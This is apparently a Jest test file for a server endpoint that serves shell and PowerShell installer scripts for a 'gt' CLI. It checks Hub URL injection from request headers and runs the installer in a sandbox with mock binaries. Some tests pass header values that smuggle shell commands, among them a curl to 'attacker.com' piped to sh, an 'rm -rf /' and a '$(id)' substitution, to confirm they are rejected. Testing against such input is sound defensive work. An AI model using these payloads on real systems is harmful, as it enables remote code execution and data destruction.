import fs from 'fs';
import os from 'os';
import path from 'path';
import crypto from 'crypto';
import { execFileSync, spawnSync } from 'child_process';
import request from 'supertest';
import app from '../src/app';

const ROOT_DIR = path.resolve(__dirname, '..');
const INSTALL_SH_PATH = path.join(ROOT_DIR, 'scripts', 'install-gt.sh');
const INSTALL_PS1_PATH = path.join(ROOT_DIR, 'scripts', 'install-gt.ps1');

function buildSandboxPathWithoutNode(mockBinDir: string): string {
  const sysTools = [
    'sh',
    'bash',
    'uname',
    'tar',
    'gzip',
    'install',
    'mv',
    'cp',
    'rm',
    'mkdir',
    'chmod',
    'mktemp',
    'grep',
    'sed',
    'cut',
    'tr',
    'awk',
    'cat',
    'head',
    'shasum',
    'sha256sum',
    'openssl',
    'dirname',
    'basename',
    'sysctl',
    'env',
    'id',
    'touch',
    'wc',
    'find',
  ];
  const posixDir = path.join(path.dirname(mockBinDir), 'posix-bin');
  fs.mkdirSync(posixDir, { recursive: true });
  const origDirs = (process.env.PATH || '/usr/bin:/bin').split(path.delimiter);
  for (const tool of sysTools) {
    for (const dir of origDirs) {
      const candidate = path.join(dir, tool);
      if (fs.existsSync(candidate)) {
        const dest = path.join(posixDir, tool);
        if (!fs.existsSync(dest)) {
          fs.symlinkSync(candidate, dest);
        }
        break;
      }
    }
  }
  return `${mockBinDir}${path.delimiter}${posixDir}`;
}

function detectHostPlatformForTest(): string {
  if (process.platform === 'linux') {
    return process.arch === 'arm64' ? 'linux-arm64' : 'linux-x64';
  }
  if (process.platform === 'darwin') {
    if (process.arch === 'arm64') return 'darwin-arm64';
    try {
      const translated = execFileSync('sysctl', ['-n', 'sysctl.proc_translated'], { encoding: 'utf8' }).trim();
      if (translated === '1') return 'darwin-arm64';
    } catch {
      // Ignore
    }
    return 'darwin-x64';
  }
  return 'linux-x64';
}

describe('Public gt CLI and installer download endpoints', () => {
  it('serves install.sh on GET /install.sh and /api/terminal/install with proper content-type', async () => {
    const res1 = await request(app).get('/install.sh');
    expect(res1.status).toBe(200);
    expect(res1.headers['content-type']).toContain('text/x-shellscript');
    expect(res1.text).toContain('Gemini Terminal (gt) CLI One-Line Installer');
    expect(res1.text).toContain('INJECTED_HUB_URL=');

    const res2 = await request(app).get('/api/terminal/install');
    expect(res2.status).toBe(200);
    expect(res2.headers['content-type']).toContain('text/x-shellscript');
    expect(res2.text).toContain('Gemini Terminal (gt) CLI One-Line Installer');
  });

  it('dynamically injects Hub URL based on Host header', async () => {
    const res = await request(app)
      .get('/install.sh')
      .set('Host', 'hub.mycompany.internal:8000');

    expect(res.status).toBe(200);
    expect(res.text).toContain('INJECTED_HUB_URL="http://hub.mycompany.internal:8000"');
    expect(res.text).toContain('gt auth login \\"$EFFECTIVE_HUB_URL\\" <your-admin-key>');
    expect(res.text).toContain('gt agent start');
  });

  it('dynamically injects Hub URL prioritizing X-Forwarded-Proto and X-Forwarded-Host', async () => {
    const res = await request(app)
      .get('/api/terminal/install')
      .set('Host', '10.0.0.5:3000')
      .set('X-Forwarded-Proto', 'https')
      .set('X-Forwarded-Host', 'terminal.example.com');

    expect(res.status).toBe(200);
    expect(res.text).toContain('INJECTED_HUB_URL="https://terminal.example.com"');
    expect(res.text).toContain('gt auth login \\"$EFFECTIVE_HUB_URL\\" <your-admin-key>');
  });

  it('handles comma-separated multi-proxy X-Forwarded-Host and X-Forwarded-Proto', async () => {
    const res = await request(app)
      .get('/install.sh')
      .set('X-Forwarded-Proto', 'https, http')
      .set('X-Forwarded-Host', 'first-proxy.org, second-proxy.internal');

    expect(res.status).toBe(200);
    expect(res.text).toContain('INJECTED_HUB_URL="https://first-proxy.org"');
  });

  it('handles array and multi-value header formats with trailing slashes and special characters safely', async () => {
    const res = await request(app)
      .get('/install.sh')
      .set('X-Forwarded-Proto', ['https, http'] as any)
      .set('X-Forwarded-Host', ['edge.example.com:8443/, backup.example.com'] as any);

    expect(res.status).toBe(200);
    expect(res.text).toContain('INJECTED_HUB_URL="https://edge.example.com:8443"');

    // Reject dollar signs and shell expansion in host
    const resDollar = await request(app)
      .get('/install.sh')
      .set('Host', 'my-$1-host.internal');

    expect(resDollar.status).toBe(200);
    expect(resDollar.text).toContain('INJECTED_HUB_URL="http://localhost"');

    const resIfs = await request(app)
      .get('/install.sh')
      .set('X-Forwarded-Host', 'evil.com/${IFS}x');

    expect(resIfs.status).toBe(200);
    expect(resIfs.text).toContain('INJECTED_HUB_URL="http://localhost"');

    // Reject shell injection payloads in X-Forwarded-Host and X-Forwarded-Proto
    const resInjected = await request(app)
      .get('/install.sh')
      .set('X-Forwarded-Proto', 'http"; rm -rf /; #')
      .set('X-Forwarded-Host', 'evil.com"; curl attacker.com | sh; #');

    expect(resInjected.status).toBe(200);
    expect(resInjected.text).toContain('INJECTED_HUB_URL="http://localhost"');
  });

  it('sets Cache-Control: no-store when GT_PUBLIC_URL is unset', async () => {
    const originalUrl = process.env.GT_PUBLIC_URL;
    delete process.env.GT_PUBLIC_URL;
    try {
      const res = await request(app).get('/install.sh');
      expect(res.status).toBe(200);
      expect(res.headers['cache-control']).toBe('no-store');
    } finally {
      if (originalUrl === undefined) delete process.env.GT_PUBLIC_URL;
      else process.env.GT_PUBLIC_URL = originalUrl;
    }
  });

  it('honors GT_PUBLIC_URL override and ignores spoofed Host / X-Forwarded headers', async () => {
    const originalUrl = process.env.GT_PUBLIC_URL;
    process.env.GT_PUBLIC_URL = 'https://pinned.example.com/';
    try {
      const res = await request(app)
        .get('/install.sh')
        .set('Host', 'spoofed.evil')
        .set('X-Forwarded-Host', 'attacker.evil');
      expect(res.status).toBe(200);
      expect(res.text).toContain('INJECTED_HUB_URL="https://pinned.example.com"');
    } finally {
      if (originalUrl === undefined) delete process.env.GT_PUBLIC_URL;
      else process.env.GT_PUBLIC_URL = originalUrl;
    }
  });

  it('preserves valid IPv6 host format [::1]:8000', async () => {
    const res = await request(app)
      .get('/install.sh')
      .set('Host', '[::1]:8000');
    expect(res.status).toBe(200);
    expect(res.text).toContain('INJECTED_HUB_URL="http://[::1]:8000"');
  });

  it('contains strict Node.js >= 18 fallback check and multi-OS installation guide in installer script', async () => {
    const res = await request(app).get('/install.sh');
    expect(res.status).toBe(200);
    expect(res.text).toContain('set -euo pipefail');
    expect(res.text).toContain('INJECTED_GT_REPO=');
    expect(res.text).toContain('INJECTED_GT_VERSION=');
    expect(res.text).not.toContain('raw.githubusercontent.com/Tonyogo/gt-hub/main/dist/gt.js');
    // Strict Node 18 check in Node fallback
    expect(res.text).toContain('[ "$NODE_MAJOR" -lt 18 ]');
    // Multi-OS installation commands
    expect(res.text).toContain('brew install node@20');
    expect(res.text).toContain('https://deb.nodesource.com/setup_20.x');
    expect(res.text).toContain('https://rpm.nodesource.com/setup_20.x');
  });

  it('passes bash -n syntax check on scripts/install-gt.sh and uses portable space-separated curl flags', () => {
    execFileSync('bash', ['-n', INSTALL_SH_PATH]);
    const shSource = fs.readFileSync(INSTALL_SH_PATH, 'utf8');
    // curl < 8.8 (including macOS curl 8.7.1) rejects --opt=val syntax with exit code 2
    expect(shSource).not.toContain('--connect-timeout=');
    expect(shSource).not.toContain('--max-time=');
    expect(shSource).toContain('--connect-timeout 10');
    expect(shSource).toContain('--max-time 60');
  });

  it('serves install.ps1 on GET /install.ps1 and /api/terminal/install.ps1 with injected config', async () => {
    expect(fs.existsSync(INSTALL_PS1_PATH)).toBe(true);
    const ps1Source = fs.readFileSync(INSTALL_PS1_PATH, 'utf8');
    expect(ps1Source).toContain('$InjectedHubUrl');
    expect(ps1Source).toContain('$InjectedGtRepo');
    expect(ps1Source).toContain('$InjectedGtVersion');
    expect(ps1Source).toContain('Get-FileHash -Algorithm SHA256');
    expect(ps1Source).toContain('Expand-Archive');
    expect(ps1Source).toContain('agent stop');
    expect(ps1Source).toContain('agent start');
    expect(ps1Source).toContain("SetEnvironmentVariable('Path'");

    const res1 = await request(app)
      .get('/install.ps1')
      .set('X-Forwarded-Proto', 'https')
      .set('X-Forwarded-Host', 'hub.example.com')
      .set('X-Forwarded-Prefix', '/sub');
    expect(res1.status).toBe(200);
    expect(res1.headers['content-type']).toContain('text/plain');
    expect(res1.text).toContain("$InjectedHubUrl = 'https://hub.example.com/sub'");

    const res2 = await request(app)
      .get('/api/terminal/install.ps1')
      .set('Host', '127.0.0.1:8000');
    expect(res2.status).toBe(200);
    expect(res2.text).toContain("$InjectedHubUrl = 'http://127.0.0.1:8000'");
  });

  it('sandbox-executes install-gt.sh with zero node on PATH, verifies SHA-256, installs atomically, and restarts running agent', () => {
    const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-install-sandbox-'));
    try {
      const mockBin = path.join(tmpRoot, 'mock-bin');
      const serveDir = path.join(tmpRoot, 'serve');
      const installDir = path.join(tmpRoot, 'install-target');
      const stageDir = path.join(tmpRoot, 'pkg-src');
      const homeDir = path.join(tmpRoot, 'home');
      const restartMarker = path.join(tmpRoot, 'agent-restarted.marker');

      fs.mkdirSync(mockBin, { recursive: true });
      fs.mkdirSync(serveDir, { recursive: true });
      fs.mkdirSync(installDir, { recursive: true });
      fs.mkdirSync(stageDir, { recursive: true });
      fs.mkdirSync(homeDir, { recursive: true });

      const platform = detectHostPlatformForTest();
      const assetName = `gt-0.1.0-${platform}.tar.gz`;
      const newBinaryScript = [
        '#!/bin/sh',
        'if [ "$1" = "-v" ]; then echo "gt 0.1.0 (rust-mock)"; exit 0; fi',
        'if [ "$1" = "agent" ] && [ "$2" = "status" ]; then echo "Status     : Running"; exit 0; fi',
        `if [ "$1" = "agent" ] && [ "$2" = "restart" ]; then echo "restarted" > "${restartMarker}"; exit 0; fi`,
        'exit 0',
      ].join('\n');

      fs.writeFileSync(path.join(stageDir, 'gt'), newBinaryScript, { mode: 0o755 });
      const tarballPath = path.join(serveDir, assetName);
      execFileSync('tar', ['-czf', tarballPath, '-C', stageDir, 'gt']);
      const realSha = crypto.createHash('sha256').update(fs.readFileSync(tarballPath)).digest('hex');

      fs.writeFileSync(
        path.join(serveDir, 'latest.json'),
        JSON.stringify({ repo: 'Tonyogo/gt-client', tag: 'v0.1.0', version: '0.1.0' })
      );
      fs.writeFileSync(path.join(serveDir, 'SHA256SUMS.txt'), `${realSha}  ${assetName}\n`);

      // Pre-existing gt binary in installDir
      const existingGt = path.join(installDir, 'gt');
      fs.writeFileSync(
        existingGt,
        [
          '#!/bin/sh',
          'if [ "$1" = "-v" ]; then echo "gt 0.0.9 (old)"; exit 0; fi',
          'exit 0',
        ].join('\n'),
        { mode: 0o755 }
      );

      // Mock curl that serves files from serveDir
      const mockCurl = [
        '#!/bin/sh',
        'OUT=""',
        'URL=""',
        'while [ "$#" -gt 0 ]; do',
        '  case "$1" in',
        '    -o) OUT="$2"; shift 2 ;;',
        '    --connect-timeout|--max-time|-m|-w) shift 2 ;;',
        '    -*) shift ;;',
        '    *) URL="$1"; shift ;;',
        '  esac',
        'done',
        'case "$URL" in',
        `  */gt/latest) cp "${path.join(serveDir, 'latest.json')}" "$OUT" ;;`,
        `  */SHA256SUMS.txt) cp "${path.join(serveDir, 'SHA256SUMS.txt')}" "$OUT" ;;`,
        `  */${assetName}) cp "${tarballPath}" "$OUT" ;;`,
        '  *) exit 22 ;;',
        'esac',
      ].join('\n');
      fs.writeFileSync(path.join(mockBin, 'curl'), mockCurl, { mode: 0o755 });

      const sandboxPath = buildSandboxPathWithoutNode(mockBin);
      const res = spawnSync('bash', [INSTALL_SH_PATH], {
        env: {
          PATH: sandboxPath,
          HOME: homeDir,
          INJECTED_HUB_URL: 'http://mock-hub.local:8000',
          GT_INSTALL_DIR: installDir,
          GT_NO_MODIFY_PATH: '1',
          SHELL: '/bin/bash',
        },
        encoding: 'utf8',
      });

      expect(res.status).toBe(0);
      expect(fs.existsSync(existingGt)).toBe(true);
      expect(fs.existsSync(path.join(homeDir, '.bashrc'))).toBe(false);
      expect(fs.existsSync(path.join(homeDir, '.zshrc'))).toBe(false);
      const stat = fs.statSync(existingGt);
      expect(stat.mode & 0o755).toBe(0o755);
      expect(fs.readFileSync(existingGt, 'utf8')).toContain('gt 0.1.0 (rust-mock)');
      expect(fs.existsSync(restartMarker)).toBe(true);
      const dirEntries = fs.readdirSync(installDir);
      expect(dirEntries).toEqual(['gt']);

      // Now test SHA-256 mismatch aborts without overwriting existing binary
      fs.writeFileSync(path.join(serveDir, 'SHA256SUMS.txt'), `${'0'.repeat(64)}  ${assetName}\n`);
      fs.writeFileSync(existingGt, '#!/bin/sh\necho "keep-existing"\n', { mode: 0o755 });
      const failRes = spawnSync('bash', [INSTALL_SH_PATH], {
        env: {
          PATH: sandboxPath,
          HOME: homeDir,
          INJECTED_HUB_URL: 'http://mock-hub.local:8000',
          GT_INSTALL_DIR: installDir,
          SHELL: '/bin/bash',
        },
        encoding: 'utf8',
      });
      expect(failRes.status).not.toBe(0);
      expect(fs.readFileSync(existingGt, 'utf8')).toContain('keep-existing');
    } finally {
      fs.rmSync(tmpRoot, { recursive: true, force: true });
    }
  });

  it('sandbox-executes GT_RUNTIME=node requiring node >= 18 and installing /gt bundle when present', () => {
    const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-node-fallback-'));
    try {
      const mockBin = path.join(tmpRoot, 'mock-bin');
      const installDir = path.join(tmpRoot, 'install-target');
      const homeDir = path.join(tmpRoot, 'home');
      const bundleFile = path.join(tmpRoot, 'gt.js');

      fs.mkdirSync(mockBin, { recursive: true });
      fs.mkdirSync(installDir, { recursive: true });
      fs.mkdirSync(homeDir, { recursive: true });

      fs.writeFileSync(
        bundleFile,
        [
          '#!/bin/sh',
          '# gt (Gemini Terminal)',
          'if [ "$1" = "-v" ]; then echo "gt 1.3.2 (node-mock)"; exit 0; fi',
          'exit 0',
        ].join('\n'),
        { mode: 0o755 }
      );

      const mockCurl = [
        '#!/bin/sh',
        'OUT=""',
        'URL=""',
        'while [ "$#" -gt 0 ]; do',
        '  case "$1" in',
        '    -o) OUT="$2"; shift 2 ;;',
        '    --connect-timeout|--max-time|-m|-w) shift 2 ;;',
        '    -*) shift ;;',
        '    *) URL="$1"; shift ;;',
        '  esac',
        'done',
        `case "$URL" in */gt) cp "${bundleFile}" "$OUT" ;; *) exit 22 ;; esac`,
      ].join('\n');
      fs.writeFileSync(path.join(mockBin, 'curl'), mockCurl, { mode: 0o755 });

      const sandboxPathNoNode = buildSandboxPathWithoutNode(mockBin);

      // 1. Without node -> exits non-zero with Node 18+ guide
      const noNodeRes = spawnSync('bash', [INSTALL_SH_PATH], {
        env: {
          PATH: sandboxPathNoNode,
          HOME: homeDir,
          GT_RUNTIME: 'node',
          INJECTED_HUB_URL: 'http://mock-hub.local:8000',
          GT_INSTALL_DIR: installDir,
          SHELL: '/bin/bash',
        },
        encoding: 'utf8',
      });
      expect(noNodeRes.status).not.toBe(0);
      expect(noNodeRes.stderr).toContain('Node.js 18+ is required');

      // 2. With mock node v20.11.0 -> installs Node bundle
      fs.writeFileSync(
        path.join(mockBin, 'node'),
        '#!/bin/sh\nif [ "$1" = "-v" ]; then echo "v20.11.0"; exit 0; fi\n',
        { mode: 0o755 }
      );
      const withNodeRes = spawnSync('bash', [INSTALL_SH_PATH], {
        env: {
          PATH: sandboxPathNoNode,
          HOME: homeDir,
          GT_RUNTIME: 'node',
          INJECTED_HUB_URL: 'http://mock-hub.local:8000',
          GT_INSTALL_DIR: installDir,
          SHELL: '/bin/bash',
        },
        encoding: 'utf8',
      });
      expect(withNodeRes.status).toBe(0);
      const installed = path.join(installDir, 'gt');
      expect(fs.existsSync(installed)).toBe(true);
      expect(fs.readFileSync(installed, 'utf8')).toContain('gt (Gemini Terminal)');
    } finally {
      fs.rmSync(tmpRoot, { recursive: true, force: true });
    }
  });

  it('auto-fallbacks to /gt Node JS bundle when Rust release acquisition fails in GT_RUNTIME=auto, while staying strict in GT_RUNTIME=rust', () => {
    const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-auto-js-fallback-'));
    try {
      const mockBin = path.join(tmpRoot, 'mock-bin');
      const installDir = path.join(tmpRoot, 'install-target');
      const homeDir = path.join(tmpRoot, 'home');
      const bundleFile = path.join(tmpRoot, 'gt.js');

      fs.mkdirSync(mockBin, { recursive: true });
      fs.mkdirSync(installDir, { recursive: true });
      fs.mkdirSync(homeDir, { recursive: true });

      fs.writeFileSync(
        bundleFile,
        [
          '#!/bin/sh',
          '# gt (Gemini Terminal)',
          'if [ "$1" = "-v" ]; then echo "gt 1.3.2 (node-fallback)"; exit 0; fi',
          'exit 0',
        ].join('\n'),
        { mode: 0o755 }
      );

      // Mock curl: fail all Rust endpoints (/gt/latest, GitHub), succeed ONLY on Hub /gt JS bundle
      const mockCurl = [
        '#!/bin/sh',
        'OUT=""',
        'URL=""',
        'while [ "$#" -gt 0 ]; do',
        '  case "$1" in',
        '    -o) OUT="$2"; shift 2 ;;',
        '    --connect-timeout|--max-time|-m|-w) shift 2 ;;',
        '    -*) shift ;;',
        '    *) URL="$1"; shift ;;',
        '  esac',
        'done',
        `case "$URL" in */gt) cp "${bundleFile}" "$OUT" ;; *) exit 22 ;; esac`,
      ].join('\n');
      fs.writeFileSync(path.join(mockBin, 'curl'), mockCurl, { mode: 0o755 });
      fs.writeFileSync(
        path.join(mockBin, 'node'),
        '#!/bin/sh\nif [ "$1" = "-v" ]; then echo "v20.11.0"; exit 0; fi\n',
        { mode: 0o755 }
      );

      const sandboxPath = buildSandboxPathWithoutNode(mockBin);

      // 1. GT_RUNTIME=rust must NOT fall back to JS bundle
      const strictRustRes = spawnSync('bash', [INSTALL_SH_PATH], {
        env: {
          PATH: sandboxPath,
          HOME: homeDir,
          GT_RUNTIME: 'rust',
          INJECTED_HUB_URL: 'http://mock-hub.local:8000',
          GT_INSTALL_DIR: installDir,
          GT_NO_MODIFY_PATH: '1',
          SHELL: '/bin/bash',
        },
        encoding: 'utf8',
      });
      expect(strictRustRes.status).not.toBe(0);
      expect(fs.existsSync(path.join(installDir, 'gt'))).toBe(false);

      // 2. Default GT_RUNTIME=auto falls back to Hub /gt JS bundle when Rust fails
      const autoFallbackRes = spawnSync('bash', [INSTALL_SH_PATH], {
        env: {
          PATH: sandboxPath,
          HOME: homeDir,
          INJECTED_HUB_URL: 'http://mock-hub.local:8000',
          GT_INSTALL_DIR: installDir,
          GT_NO_MODIFY_PATH: '1',
          SHELL: '/bin/bash',
        },
        encoding: 'utf8',
      });
      expect(autoFallbackRes.status).toBe(0);
      expect(autoFallbackRes.stdout + autoFallbackRes.stderr).toContain('Falling back to');
      const installed = path.join(installDir, 'gt');
      expect(fs.existsSync(installed)).toBe(true);
      expect(fs.readFileSync(installed, 'utf8')).toContain('gt (Gemini Terminal)');
    } finally {
      fs.rmSync(tmpRoot, { recursive: true, force: true });
    }
  });

  it('serves gt.js on GET /gt and /api/terminal/gt', async () => {
    const res1 = await request(app).get('/gt');
    expect(res1.status).toBe(200);
    expect(res1.text).toContain('gt (Gemini Terminal)');

    const res2 = await request(app).get('/api/terminal/gt');
    expect(res2.status).toBe(200);
    expect(res2.text).toContain('gt (Gemini Terminal)');
  });

  it('honors valid X-Forwarded-Prefix and strips malicious prefix on /install.sh', async () => {
    const resValid = await request(app)
      .get('/install.sh')
      .set('X-Forwarded-Proto', 'https')
      .set('X-Forwarded-Host', 'terminal.example.com')
      .set('X-Forwarded-Prefix', '/gt-hub/');
    expect(resValid.status).toBe(200);
    expect(resValid.text).toContain('INJECTED_HUB_URL="https://terminal.example.com/gt-hub"');

    const resEvil = await request(app)
      .get('/install.sh')
      .set('X-Forwarded-Proto', 'https')
      .set('X-Forwarded-Host', 'terminal.example.com')
      .set('X-Forwarded-Prefix', '/bad$(id)');
    expect(resEvil.status).toBe(200);
    expect(resEvil.text).toContain('INJECTED_HUB_URL="https://terminal.example.com"');
  });
});
